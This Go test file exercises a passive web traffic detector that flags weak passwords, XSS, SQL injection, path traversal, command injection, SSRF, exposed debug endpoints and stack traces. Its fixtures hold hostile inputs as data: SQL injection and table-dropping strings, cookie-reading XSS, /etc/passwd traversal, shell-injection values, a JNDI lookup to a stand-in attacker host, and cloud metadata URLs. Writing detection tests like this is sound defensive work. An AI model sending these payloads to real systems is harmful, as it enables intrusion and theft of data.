package detector

import (
	"encoding/json"
	"net/http"
	"strings"
	"testing"
	"time"

	"ocula/agent/internal/protocol"
)

func hasSignal(signals []protocol.SecuritySignal, signalType string) (protocol.SecuritySignal, bool) {
	for _, s := range signals {
		if s.SignalType == signalType {
			return s, true
		}
	}
	return protocol.SecuritySignal{}, false
}

func TestWeakPasswordDetectionAndZeroPlaintextRedline(t *testing.T) {
	if len(commonWeakPasswords) < 100 {
		t.Fatalf("expected at least 100 weak passwords in built-in dictionary, got %d", len(commonWeakPasswords))
	}

	cases := []struct {
		name        string
		rawQuery    string
		contentType string
		reqBody     string
		respBody    string
		weakValue   string
		wantLoc     string
	}{
		{
			name:        "json_password_lowercase",
			contentType: "application/json",
			reqBody:     `{"username":"alice","password":"Password123"}`,
			respBody:    `{"code":401,"echo":{"password":"Password123"}}`,
			weakValue:   "Password123",
			wantLoc:     "$.password",
		},
		{
			name:        "json_newPassword_nested",
			contentType: "application/json",
			reqBody:     `{"account":{"oldPassword":"Qwerty123","newPassword":"Strong#Unique99!"}}`,
			weakValue:   "Qwerty123",
			wantLoc:     "$.account.oldPassword",
		},
		{
			name:        "json_numeric_password",
			contentType: "application/json",
			reqBody:     `{"user":"bob","passwd":123456}`,
			respBody:    `{"passwd":123456}`,
			weakValue:   "123456",
			wantLoc:     "$.passwd",
		},
		{
			name:        "form_urlencoded_pwd",
			contentType: "application/x-www-form-urlencoded",
			reqBody:     "user=admin&pwd=Admin123",
			weakValue:   "Admin123",
			wantLoc:     "$.form.pwd",
		},
		{
			name:      "query_newPassword",
			rawQuery:  "user=ops&newPassword=LetMeIn",
			weakValue: "LetMeIn",
			wantLoc:   "$.query.newPassword",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			headers := http.Header{}
			if tc.contentType != "" {
				headers.Set("Content-Type", tc.contentType)
			}
			ev := BuildEvent(HTTPExchange{
				OccurredAt:     time.Date(2026, 12, 6, 10, 0, 0, 0, time.UTC),
				Host:           "auth.demo.local",
				Method:         http.MethodPost,
				RawPath:        "/api/v1/auth/login",
				RawQuery:       tc.rawQuery,
				RequestHeaders: headers,
				RequestBody:    tc.reqBody,
				StatusCode:     401,
				ResponseBody:   tc.respBody,
				SourceIP:       "10.0.0.10",
			})

			sig, ok := hasSignal(ev.SecuritySignals, protocol.SignalWeakPassword)
			if !ok {
				t.Fatalf("expected weak_password signal, got %+v", ev.SecuritySignals)
			}
			if sig.SampleSnippet != WeakPasswordMaskedSnippet {
				t.Fatalf("weak_password SampleSnippet = %q, want %q", sig.SampleSnippet, WeakPasswordMaskedSnippet)
			}
			if sig.Location != tc.wantLoc {
				t.Errorf("weak_password Location = %q, want %q", sig.Location, tc.wantLoc)
			}

			// CRITICAL SECURITY REDLINE: raw weak password plaintext MUST NOT appear in
			// sampleSnippet or ANY Masked* / Findings / RawPath / SecuritySignals fields.
			auditPayload, err := json.Marshal(struct {
				RawPath               string                    `json:"rawPath"`
				MaskedRequest         protocol.MaskedRequest    `json:"maskedRequest"`
				MaskedResponseSnippet string                    `json:"maskedResponseSnippet"`
				Findings              []protocol.IngestFinding  `json:"findings"`
				SecuritySignals       []protocol.SecuritySignal `json:"securitySignals"`
			}{
				RawPath:               ev.RawPath,
				MaskedRequest:         ev.MaskedRequest,
				MaskedResponseSnippet: ev.MaskedResponseSnippet,
				Findings:              ev.Findings,
				SecuritySignals:       ev.SecuritySignals,
			})
			if err != nil {
				t.Fatal(err)
			}
			auditStr := string(auditPayload)
			if strings.Contains(strings.ToLower(auditStr), strings.ToLower(tc.weakValue)) {
				t.Fatalf("REDLINE VIOLATION: weak password plaintext %q leaked in masked event fields:\n%s", tc.weakValue, auditStr)
			}
		})
	}

	// Strong password must NOT trigger weak_password.
	strongEv := BuildEvent(HTTPExchange{
		Host:           "auth.demo.local",
		Method:         http.MethodPost,
		RawPath:        "/api/v1/auth/login",
		RequestHeaders: http.Header{"Content-Type": {"application/json"}},
		RequestBody:    `{"username":"alice","password":"K9!xR2#vL7$mQ4@pZ8"}`,
		StatusCode:     200,
	})
	if _, ok := hasSignal(strongEv.SecuritySignals, protocol.SignalWeakPassword); ok {
		t.Errorf("unexpected weak_password signal for strong password: %+v", strongEv.SecuritySignals)
	}
}

func TestAllTenWebSecuritySignals(t *testing.T) {
	// 1. weak_password + 2. cleartext_basic_auth
	t.Run("cleartext_basic_auth", func(t *testing.T) {
		ev := BuildEvent(HTTPExchange{
			Host:           "api.demo.local",
			Method:         http.MethodGet,
			RawPath:        "/api/v1/admin",
			RequestHeaders: http.Header{"Authorization": {"Basic YWRtaW46MTIzNDU2"}},
			StatusCode:     200,
		})
		sig, ok := hasSignal(ev.SecuritySignals, protocol.SignalCleartextBasicAuth)
		if !ok {
			t.Fatalf("expected cleartext_basic_auth signal, got %+v", ev.SecuritySignals)
		}
		if strings.Contains(sig.SampleSnippet, "YWRtaW46MTIzNDU2") {
			t.Fatalf("basic auth credentials leaked in SampleSnippet: %q", sig.SampleSnippet)
		}
	})

	// 3. xss_payload + 4. xss_reflected (and negative check when HTML-escaped)
	t.Run("xss_payload_and_reflected", func(t *testing.T) {
		ev := BuildEvent(HTTPExchange{
			Host:         "web.demo.local",
			Method:       http.MethodGet,
			RawPath:      "/api/v1/search",
			RawQuery:     "q=%3Cscript%3Ealert(1)%3C%2Fscript%3E",
			StatusCode:   200,
			ResponseBody: "<html><body>Results for: <script>alert(1)</script></body></html>",
		})
		if _, ok := hasSignal(ev.SecuritySignals, protocol.SignalXSSPayload); !ok {
			t.Errorf("expected xss_payload signal, got %+v", ev.SecuritySignals)
		}
		if _, ok := hasSignal(ev.SecuritySignals, protocol.SignalXSSReflected); !ok {
			t.Errorf("expected xss_reflected signal, got %+v", ev.SecuritySignals)
		}

		// Escaped response should NOT trigger xss_reflected.
		escapedEv := BuildEvent(HTTPExchange{
			Host:         "web.demo.local",
			Method:       http.MethodGet,
			RawPath:      "/api/v1/search",
			RawQuery:     "q=%3Cscript%3Ealert(1)%3C%2Fscript%3E",
			StatusCode:   200,
			ResponseBody: "<html><body>Results for: &lt;script&gt;alert(1)&lt;/script&gt;</body></html>",
		})
		if _, ok := hasSignal(escapedEv.SecuritySignals, protocol.SignalXSSPayload); !ok {
			t.Errorf("expected xss_payload for escaped response case")
		}
		if _, ok := hasSignal(escapedEv.SecuritySignals, protocol.SignalXSSReflected); ok {
			t.Errorf("did not expect xss_reflected when HTML is escaped: %+v", escapedEv.SecuritySignals)
		}

		// Non-tag XSS patterns (onerror=, onload=, javascript:, <svg, document.cookie)
		for _, payload := range []string{"onerror=alert(1)", "onload=x()", "javascript:void(0)", "<svg/onload=1>", "document.cookie"} {
			subEv := BuildEvent(HTTPExchange{
				Host:         "web.demo.local",
				Method:       http.MethodGet,
				RawPath:      "/api/v1/search",
				RawQuery:     "q=" + payload,
				StatusCode:   400,
				ResponseBody: payload,
			})
			if _, ok := hasSignal(subEv.SecuritySignals, protocol.SignalXSSPayload); !ok {
				t.Errorf("expected xss_payload for %q", payload)
			}
			if _, ok := hasSignal(subEv.SecuritySignals, protocol.SignalXSSReflected); ok {
				t.Errorf("did not expect xss_reflected when statusCode != 200 for %q", payload)
			}
		}
	})

	// 5. sqli_payload + 6. sql_error_leak
	t.Run("sqli_payload_and_sql_error_leak", func(t *testing.T) {
		sqliPayloads := []string{
			"1 UNION SELECT username,password FROM users",
			"admin' OR '1'='1",
			"1' or 1=1--",
			"1 AND SLEEP(5)",
			"1 AND BENCHMARK(1000000,MD5(1))",
			"1; WAITFOR DELAY '0:0:5'",
			"1; DROP TABLE users;--",
		}
		for _, p := range sqliPayloads {
			ev := BuildEvent(HTTPExchange{
				Host:       "api.demo.local",
				Method:     http.MethodGet,
				RawPath:    "/api/v1/items",
				RawQuery:   "id=" + p,
				StatusCode: 500,
			})
			if _, ok := hasSignal(ev.SecuritySignals, protocol.SignalSQLiPayload); !ok {
				t.Errorf("expected sqli_payload for %q, got %+v", p, ev.SecuritySignals)
			}
		}

		sqlErrors := []string{
			"You have an error in your SQL syntax; check the manual",
			"ORA-00933: SQL command not properly ended",
			"org.postgresql.util.PSQLException: ERROR: syntax error",
			"SQLSTATE[42000]: Syntax error or access violation",
			"org.sqlite.SQLiteException: [SQLITE_ERROR]",
			"Microsoft OLEDB Provider for SQL Server error",
		}
		for _, errBody := range sqlErrors {
			ev := BuildEvent(HTTPExchange{
				Host:         "api.demo.local",
				Method:       http.MethodGet,
				RawPath:      "/api/v1/items",
				StatusCode:   500,
				ResponseBody: errBody,
			})
			if _, ok := hasSignal(ev.SecuritySignals, protocol.SignalSQLErrorLeak); !ok {
				t.Errorf("expected sql_error_leak for %q, got %+v", errBody, ev.SecuritySignals)
			}
		}

		// No false positive for "fedora-0"
		fpEv := BuildEvent(HTTPExchange{
			Host:         "api.demo.local",
			Method:       http.MethodGet,
			RawPath:      "/api/v1/os",
			StatusCode:   200,
			ResponseBody: `{"distro":"fedora-01"}`,
		})
		if _, ok := hasSignal(fpEv.SecuritySignals, protocol.SignalSQLErrorLeak); ok {
			t.Errorf("unexpected sql_error_leak false positive on fedora-01")
		}
	})

	// 7. path_traversal
	t.Run("path_traversal", func(t *testing.T) {
		samples := []string{
			"../../etc/passwd",
			"%2e%2e%2fetc%2fpasswd",
			"/etc/passwd",
			"C:\\Windows\\win.ini",
			"C:\\boot.ini",
		}
		for _, s := range samples {
			ev := BuildEvent(HTTPExchange{
				Host:       "api.demo.local",
				Method:     http.MethodGet,
				RawPath:    "/api/v1/files",
				RawQuery:   "path=" + s,
				StatusCode: 400,
			})
			if _, ok := hasSignal(ev.SecuritySignals, protocol.SignalPathTraversal); !ok {
				t.Errorf("expected path_traversal for %q, got %+v", s, ev.SecuritySignals)
			}
		}
	})

	// 8. cmd_injection_or_ssrf
	t.Run("cmd_injection_or_ssrf", func(t *testing.T) {
		samples := []struct {
			rawQuery string
			header   http.Header
		}{
			{rawQuery: "host=127.0.0.1; cat /etc/hosts"},
			{rawQuery: "q=$(whoami)"},
			{rawQuery: "q=`id`"},
			{header: http.Header{"User-Agent": {"${jndi:ldap://evil.example/a}"}}},
			{rawQuery: "url=http://169.254.169.254/latest/meta-data/"},
			{rawQuery: "url=http://100.100.100.200/latest/meta-data/"},
			{rawQuery: "url=http://metadata.google.internal/computeMetadata/v1/"},
			{rawQuery: "url=file:///etc/hosts"},
		}
		for i, s := range samples {
			ev := BuildEvent(HTTPExchange{
				Host:           "api.demo.local",
				Method:         http.MethodGet,
				RawPath:        "/api/v1/fetch",
				RawQuery:       s.rawQuery,
				RequestHeaders: s.header,
				StatusCode:     200,
			})
			if _, ok := hasSignal(ev.SecuritySignals, protocol.SignalCmdInjectionOrSSRF); !ok {
				t.Errorf("case %d: expected cmd_injection_or_ssrf, got %+v", i, ev.SecuritySignals)
			}
		}
	})

	// 9. sensitive_debug_path
	t.Run("sensitive_debug_path", func(t *testing.T) {
		for _, file := range []string{"springfox.css", "springfox.js", "swagger-ui-standalone-preset.js", "assets/icon.png", "fonts/ui.WOFF2", "bundle%2Ejs?v=2"} {
			if _, ok := matchSensitiveDebugPath("/app/swagger-ui/" + file); ok {
				t.Errorf("unexpected debug path hit for %q", file)
			}
		}
		paths := []string{
			"/.env",
			"/.git/config",
			"/actuator/env",
			"/actuator/heapdump",
			"/swagger-ui/index.html",
			"/v3/api-docs",
			"/druid/index.html",
			"/phpinfo.php",
		}
		for _, p := range paths {
			ev200 := BuildEvent(HTTPExchange{
				Host:         "api.demo.local",
				Method:       http.MethodGet,
				RawPath:      p,
				StatusCode:   200,
				ResponseBody: "APP_ENV=prod",
			})
			if _, ok := hasSignal(ev200.SecuritySignals, protocol.SignalSensitiveDebugPath); !ok {
				t.Errorf("expected sensitive_debug_path for 200 %q, got %+v", p, ev200.SecuritySignals)
			}

			ev404 := BuildEvent(HTTPExchange{
				Host:       "api.demo.local",
				Method:     http.MethodGet,
				RawPath:    p,
				StatusCode: 404,
			})
			if _, ok := hasSignal(ev404.SecuritySignals, protocol.SignalSensitiveDebugPath); ok {
				t.Errorf("did not expect sensitive_debug_path for 404 %q", p)
			}
		}
	})

	// 10. stack_trace_leak
	t.Run("stack_trace_leak", func(t *testing.T) {
		traces := []string{
			"java.lang.RuntimeException: boom\n\tat java.base/java.lang.Thread.run(Thread.java:833)",
			"java.lang.NullPointerException: Cannot invoke method",
			"Traceback (most recent call last):\n  File \"app.py\", line 12",
			"<html><body><h1>Whitelabel Error Page</h1></body></html>",
			"TypeError: x is undefined\n    at Object.<anonymous> (/srv/app.js:42:13)",
		}
		for _, trace := range traces {
			ev := BuildEvent(HTTPExchange{
				Host:         "api.demo.local",
				Method:       http.MethodGet,
				RawPath:      "/api/v1/crash",
				StatusCode:   500,
				ResponseBody: trace,
			})
			if _, ok := hasSignal(ev.SecuritySignals, protocol.SignalStackTraceLeak); !ok {
				t.Errorf("expected stack_trace_leak for %q, got %+v", trace, ev.SecuritySignals)
			}
		}
	})
}

func TestEphemeralRawTriggeredBySecuritySignalsOnly(t *testing.T) {
	ev := BuildEvent(HTTPExchange{
		OccurredAt:          time.Date(2026, 12, 6, 12, 0, 0, 0, time.UTC),
		Host:                "api.demo.local",
		Method:              http.MethodGet,
		RawPath:             "/api/v1/fetch",
		RawQuery:            "url=http://169.254.169.254/latest/meta-data/",
		StatusCode:          200,
		ResponseBody:        `{"ok":true}`,
		IncludeEphemeralRaw: true,
	})
	if len(ev.Findings) != 0 {
		t.Fatalf("expected 0 sensitive findings, got %+v", ev.Findings)
	}
	if _, ok := hasSignal(ev.SecuritySignals, protocol.SignalCmdInjectionOrSSRF); !ok {
		t.Fatalf("expected cmd_injection_or_ssrf signal, got %+v", ev.SecuritySignals)
	}
	if ev.EphemeralRaw == nil {
		t.Fatal("expected EphemeralRaw to be populated when IncludeEphemeralRaw=true and SecuritySignals is non-empty")
	}
	if !strings.Contains(ev.EphemeralRaw.RequestSnippet, "169.254.169.254") {
		t.Errorf("expected EphemeralRaw.RequestSnippet to contain attack payload, got %q", ev.EphemeralRaw.RequestSnippet)
	}
}

func TestPassiveWebEvidence(t *testing.T) {
	for _, tc := range []struct{ query, signal string }{
		{"q=union%2F**%2Fselect+sample", protocol.SignalSQLiPayload},
		{"q=%253Cscript%253Esample%253C%252Fscript%253E", protocol.SignalXSSPayload},
		{"q=%252e%252e%255csample", protocol.SignalPathTraversal},
	} {
		e := BuildEvent(HTTPExchange{Host: "example.test", Method: "GET", RawPath: "/search", RawQuery: tc.query, StatusCode: 200})
		if s, ok := hasSignal(e.SecuritySignals, tc.signal); !ok || strings.Contains(s.SampleSnippet, "sample") {
			t.Errorf("missing or unmasked %s: %+v", tc.signal, e.SecuritySignals)
		}
	}
	const marker = "<script>sample</script>"
	for _, tc := range []struct {
		mime, body string
		want       bool
	}{
		{"text/html; charset=UTF-8", "<p>" + marker + "</p>", true},
		{"text/html", "<script>template</script>", false},
		{"text/html", "&lt;script&gt;sample&lt;/script&gt;", false},
		{"application/json", `{"q":"` + marker + `"}`, false},
		{"text/plain", marker, false},
	} {
		e := BuildEvent(HTTPExchange{Host: "example.test", Method: "GET", RawPath: "/search", RawQuery: "q=%3Cscript%3Esample%3C%2Fscript%3E", StatusCode: 200, ResponseBody: tc.body, ResponseHeaders: http.Header{"Content-Type": {tc.mime}}})
		if _, ok := hasSignal(e.SecuritySignals, protocol.SignalXSSReflected); ok != tc.want {
			t.Errorf("reflection mismatch for %+v", tc)
		}
	}
}
